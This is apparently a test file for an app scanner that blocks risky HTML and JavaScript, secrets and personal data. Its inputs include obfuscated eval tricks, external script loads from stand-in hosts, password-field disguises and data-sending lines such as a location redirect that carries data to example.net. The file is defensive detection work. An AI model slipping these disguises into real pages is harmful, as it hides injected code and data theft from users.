import { expect, test } from "bun:test";
import { type AppManifestV1, isValidSlug, normalizeAppSlug, RESERVED_SLUGS, scanApp } from "../src/local-apps";

test("slug length, normalization, reserved labels and punycode", () => {
  for (const slug of ["x", "xy", "-aaa", "abc-", "a--", "a_b", "xn--shop", "a".repeat(41), ...RESERVED_SLUGS])
    expect(isValidSlug(slug)).toBe(false);
  for (const slug of ["a-b", "a".repeat(40), normalizeAppSlug(" My-Store ")]) expect(isValidSlug(slug)).toBe(true);
});

test("dangerous forms, script capabilities, undeclared calls and secrets are blocking", () => {
  for (const html of [
    '<script defer src="https://bad.example/x"></script>',
    "<script src=/x>",
    "<link href='https://cdn.example' rel=stylesheet>",
    'eval("x")',
    'new Function("return 1")',
    "document.write(1)",
    'document["cookie"]',
    "top.location.href",
    "parent.location",
    '<input required type="password">',
    "<input autocomplete=cc-number>",
    "doug.db.collection('people')",
    'dougbot.connectors.call("git","list")',
    'atob("bm8=")',
    'const apiKey = "abcdefghi"',
    "Bearer abcdefghijk",
    'document/**/.write("a")',
    'window["ev"+"al"]("x")',
    "/* Bearer abcdefghijk */",
    "document?.cookie",
    "<input type='pass&#119;ord'>",
  ]) {
    const report = scanApp(html, { version: 1 }, "private");
    expect(report.blocked, html).toBe(true);
    expect(report.ok).toBe(false);
    expect(JSON.stringify(report)).not.toContain("abcdefghi");
  }
});
test("stable preflight findings, declared tools inside workspace, warnings contain no PII", () => {
  const m: AppManifestV1 = {
    version: 1,
    uses: ["git:list"],
    collections: [
      { name: "people", preset: "inbox", fields: {} },
      { name: "feed", preset: "published", fields: {} },
    ],
  };
  const code = 'dougbot.connectors.call("git","list",{}); doug.db.collection("people")';
  expect(scanApp(code, m, "workspace").ok).toBe(true);
  for (const v of ["invited", "public"] as const) expect(scanApp(code, m, v).blocked).toBe(true);
  const html = '<a href="https://example.org">private@example.org</a>';
  const report = scanApp(html, { ...m, uses: [] }, "public");
  expect(report).toEqual(scanApp(html, { ...m, uses: [] }, "public"));
  expect(report.blocked).toBe(false);
  expect(report.findings.map((f) => f.code).sort()).toEqual(["external_url", "inbox", "pii", "published"]);
  expect(JSON.stringify(report)).not.toContain("private@example.org");
  expect(scanApp("doug.db.collection(foo)", m, "workspace").blocked).toBe(true);
  expect(
    scanApp(
      "<h1>OK</h1>",
      {
        version: 1,
        collections: Array.from({ length: 21 }, (_, i) => ({ name: `c${i}`, preset: "team", fields: {} })),
      },
      "public",
    ).blocked,
  ).toBe(true);
});

test("public scanning handles long free text around Pix and still detects a Pix key", () => {
  const html = `Pix ${"x".repeat(30000)}`;
  expect(scanApp(html, { version: 1 }, "public").findings).toHaveLength(0);
  expect(
    scanApp("Pix: 4e0fa117-a1ba-41f2-8ea9-17aac1537420", { version: 1 }, "public").findings.map((f) => f.code),
  ).toContain("pii");
});

const codesOf = (html: string, manifest: AppManifestV1 = { version: 1 }, visibility: "public" | "private" = "public") =>
  scanApp(html, manifest, visibility).findings.map((f) => `${f.severity}:${f.code}`);

test("markup is read as a browser reads it, and no disguise hides what an app must not do", () => {
  for (const [html, code] of [
    ['<script title=">" src="https://example.net/a.js"></script>', "external_script"],
    ['<!--><script src="https://example.net/a.js"></script>', "external_script"],
    ['<svg><script xlink:href="https://example.net/a.js"></script></svg>', "external_script"],
    ['<link title=">" rel="&#115;tylesheet" href="/a.css">', "external_stylesheet"],
    ['<style>@import"https://example.net/a.css"</style>', "external_stylesheet"],
    ["<style>@\\69mport/**/url(//example.net)</style>", "external_stylesheet"],
    ['<link rel="dns-prefetch" href="//secret.example.net">', "external_request"],
    ['<base target=_self href="https://example.net/">', "external_request"],
    ['<meta content="0;url=https://example.net" http-equiv="Refresh">', "external_request"],
    ['<form action="https://example.net/in"><button>Go</button></form>', "external_request"],
    ['<button formaction="//example.net">Go</button>', "external_request"],
    ['<iframe srcdoc="&lt;script&gt;1&lt;/script&gt;"></iframe>', "external_request"],
    ['<a href="java&Tab;script&colon;run()">x</a>', "obfuscated_script"],
    ['<input title=">" type="password">', "sensitive_input"],
    ['<input name="cardNumber">', "sensitive_input"],
    ['<input id="user_password">', "sensitive_input"],
    ["<input aria-label='Número do cartão'>", "sensitive_input"],
    ['<button onclick="eval(this.value)">x</button>', "dynamic_code"],
    ["<style>b{background:url(https://example.net/x.png)}</style><b></b>", "external_url"],
    ['<img srcset="a.png 1x, https://example.net/b.png 2x">', "external_url"],
    ['<a href="\\\\example.net">x</a>', "external_url"],
  ] as const)
    expect(codesOf(html).join(), html).toContain(code);
});

test("code is read without its comments, pieces, escapes and optional calls", () => {
  for (const [code, finding] of [
    ['import{a}from"three"', "external_script"],
    ['import {\n  a,\n} from "https://example.net/a.js"', "external_script"],
    ['import * as THREE from "three"', "external_script"],
    ['let a = 1;/*x*/import "chart.js"', "external_script"],
    ['import/**/("https://example.net/a.js")', "external_script"],
    ['export * from "https://example.net/a.js"', "external_script"],
    ['(0, eval)("x")', "dynamic_code"],
    ['eval?.("x")', "dynamic_code"],
    ["const run = eval;", "dynamic_code"],
    ['\\u0065val("x")', "dynamic_code"],
    ["Function`return 1`", "dynamic_code"],
    ['Reflect.construct(Function, ["return 1"])', "dynamic_code"],
    ['(() => {}).constructor("return 1")()', "dynamic_code"],
    ["[].at.constructor.constructor", "dynamic_code"],
    ["Reflect.get(window, \"ev\" + 'al')", "dynamic_code"],
    ["setTimeout(`go()`, 1)", "dynamic_code"],
    ['const s = document.createElement("script")', "dynamic_code"],
    ['fetch("https://example.net")', "external_request"],
    ["window.fetch.call(null, u)", "external_request"],
    ['self["fe" + "tch"](u)', "external_request"],
    ["const go = fetch;", "external_request"],
    ["new XMLHttpRequest()", "external_request"],
    ["new WebSocket(u)", "external_request"],
    ["navigator.sendBeacon(u)", "external_request"],
    ['location.href = "https://example.net/?" + data', "external_request"],
    ['field.setAttribute("type", "password")', "sensitive_input"],
    ["String.fromCharCode(101, 118, 97, 108)", "obfuscated_script"],
    ['const s = "\\x65\\x76\\x61\\x6c"', "obfuscated_script"],
    ["doug?.db.collection('people')", "undeclared_collection"],
  ] as const)
    expect(codesOf(`<script>${code}</script>`).join(), code).toContain(`block:${finding}`);
});

test("words, data and ordinary code are not mistaken for what is blocked", () => {
  for (const html of [
    "<h2>Import (CSV)</h2><p>Import contacts from 'Excel'. Function (optional). JavaScript: the basics</p>",
    "<p>The Basic subscription, and the basic information you need</p>",
    '<!-- <script src="https://example.net/a.js"></script> --><p>Hi</p>',
    '<form action="#"><input type="checkbox" id="show-password"><a href="javascript:void(0)">x</a></form>',
    '<script>const t = "informa\\u00e7\\u00e3o \\ud83d\\ude00"; const col = String.fromCharCode(65 + i);</script>',
    "<script>const token = crypto.randomUUID(); let secret = pick(words); const style = { token: '--ink' };</script>",
    "<script>if (f instanceof Function) f(); class A { constructor(a) { this.a = a } }</script>",
    "<script>new THREE.Scene(); new Chart(el, {}); doug.state.get('k');</script>",
    '<svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0"/></svg>',
    `<img src="data:image/png;base64,${"A".repeat(1_500_000)}">`,
  ])
    expect(codesOf(html), html.slice(0, 120)).toEqual([]);
});

test("an app for invited people is checked for personal data, and a page made to stall the check is read once", () => {
  expect(scanApp("<p>user@example.net</p>", { version: 1 }, "invited").findings.map((f) => f.code)).toEqual(["pii"]);
  expect(scanApp("<p>ok</p>\n<form action='/x'></form>", { version: 1 }, "public").findings[0]?.code).toBe(
    "external_request",
  );
  const started = performance.now();
  for (const piece of ["/*", "<link rel=", "import a ", '"+ ', "<script ", "token=", "[ ", "export {", "= "])
    scanApp(`<script>${piece.repeat(Math.floor(300_000 / piece.length))}`, { version: 1 }, "public");
  for (const piece of ["<link rel=", "<input ", "&#", "<a href='"])
    scanApp(piece.repeat(Math.floor(300_000 / piece.length)), { version: 1 }, "public");
  expect(performance.now() - started).toBeLessThan(10_000);
}, 60_000);
